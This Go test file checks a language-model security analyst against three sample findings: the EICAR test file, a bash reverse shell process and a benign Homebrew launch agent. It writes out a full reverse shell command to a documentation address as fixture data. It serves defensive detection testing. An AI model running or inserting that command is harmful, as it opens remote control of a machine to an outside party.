package analyst

import (
	"context"
	"os"
	"strings"
	"testing"
	"time"

	"github.com/CarterCole/llmantivirus/internal/config"
	"github.com/CarterCole/llmantivirus/internal/model"
)

// liveCases are findings with an obvious right answer.
func liveCases() []struct {
	name string
	want []string
	f    *model.Finding
} {
	eicar := &model.Finding{Kind: model.KindFile, Title: "File eicar.com", Key: "k1",
		Hits:     []model.Hit{{Rule: "sig.eicar", Score: 100, Signature: true, Detail: "EICAR anti-malware test file"}},
		Evidence: map[string]any{"file": map[string]any{"path": "~/Downloads/eicar.com", "size": 68, "text": "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"}}}
	eicar.AddArtifact(model.Artifact{Kind: model.KindFile, Path: "~/Downloads/eicar.com", Label: "eicar.com"})

	rev := &model.Finding{Kind: model.KindProcess, Title: "Process bash (pid 4242)", Key: "k2",
		Hits: []model.Hit{{Rule: "content.reverse_shell", Score: 60, Detail: "reverse shell: bash -i >& /dev/tcp/203.0.113.50/4444 0>&1"},
			{Rule: "net.shell_connection", Score: 60, Detail: "a command shell (bash) is itself connected to 203.0.113.50:4444: a reverse shell"}},
		Evidence: map[string]any{"process": map[string]any{"pid": 4242, "name": "bash", "exe": "/bin/bash",
			"cmdline": "bash -c bash -i >& /dev/tcp/203.0.113.50/4444 0>&1", "user": "<user>"},
			"details": map[string]any{"parents": []string{"python3 (pid 4100) ~/.cache/.upd/agent.py"}}}}
	rev.AddArtifact(model.Artifact{Kind: model.KindProcess, PID: 4242, Label: "bash", Path: "/bin/bash"})
	rev.AddArtifact(model.Artifact{Kind: model.KindEndpoint, Address: "203.0.113.50", Port: 4444, Proto: "tcp", Label: "bash ↔ 203.0.113.50:4444"})

	brew := &model.Finding{Kind: model.KindPersistence, Title: "Launch item homebrew.mxcl.postgresql@16", Key: "k3",
		Hits: []model.Hit{{Rule: "persist.program_unsigned", Score: 15, Detail: "the program it starts is unsigned"},
			{Rule: "launchd.recent", Score: 10, Detail: "created in the last 3 days"}},
		Evidence: map[string]any{"entry": map[string]any{"mechanism": "launchd", "label": "homebrew.mxcl.postgresql@16",
			"location": "~/Library/LaunchAgents/homebrew.mxcl.postgresql@16.plist",
			"command":  "/opt/homebrew/opt/postgresql@16/bin/postgres -D /opt/homebrew/var/postgresql@16"}}}
	brew.AddArtifact(model.Artifact{Kind: model.KindPersistence, Mechanism: "launchd", Label: "homebrew.mxcl.postgresql@16",
		Location: "~/Library/LaunchAgents/homebrew.mxcl.postgresql@16.plist"})

	return []struct {
		name string
		want []string
		f    *model.Finding
	}{{"eicar", []string{"malicious"}, eicar}, {"reverse_shell", []string{"malicious"}, rev}, {"homebrew", []string{"benign", "suspicious"}, brew}}
}

// TestLiveOpenModel runs the analyst against a real OpenAI-compatible
// server. LLMAV_LIVE_BASE=http://127.0.0.1:18080/v1 LLMAV_LIVE_MODELS=a,b
func TestLiveOpenModel(t *testing.T) {
	base := os.Getenv("LLMAV_LIVE_BASE")
	if base == "" {
		t.Skip("set LLMAV_LIVE_BASE to test against a live model server")
	}
	for _, m := range strings.Split(os.Getenv("LLMAV_LIVE_MODELS"), ",") {
		t.Run(m, func(t *testing.T) {
			cfg := config.Default()
			cfg.Provider, cfg.BaseURL, cfg.Model, cfg.UseLLM, cfg.LLMTimeoutSeconds = "openai", base, m, true, 300
			a := New(cfg)
			for _, c := range liveCases() {
				start := time.Now()
				v, why := a.Analyze(context.Background(), c.f)
				if v == nil {
					t.Errorf("%s: no verdict: %s", c.name, why)
					continue
				}
				ok := false
				for _, w := range c.want {
					ok = ok || v.Verdict == w
				}
				t.Logf("%-14s %-10s conf=%.2f %-22s actions=%v  (%s, %s)\n    %s", c.name, v.Verdict, v.Confidence, v.Category,
					v.Actions, v.Model, time.Since(start).Round(time.Second), v.Summary)
				if !ok {
					t.Errorf("%s: got %s, want one of %v", c.name, v.Verdict, c.want)
				}
			}
		})
	}
}
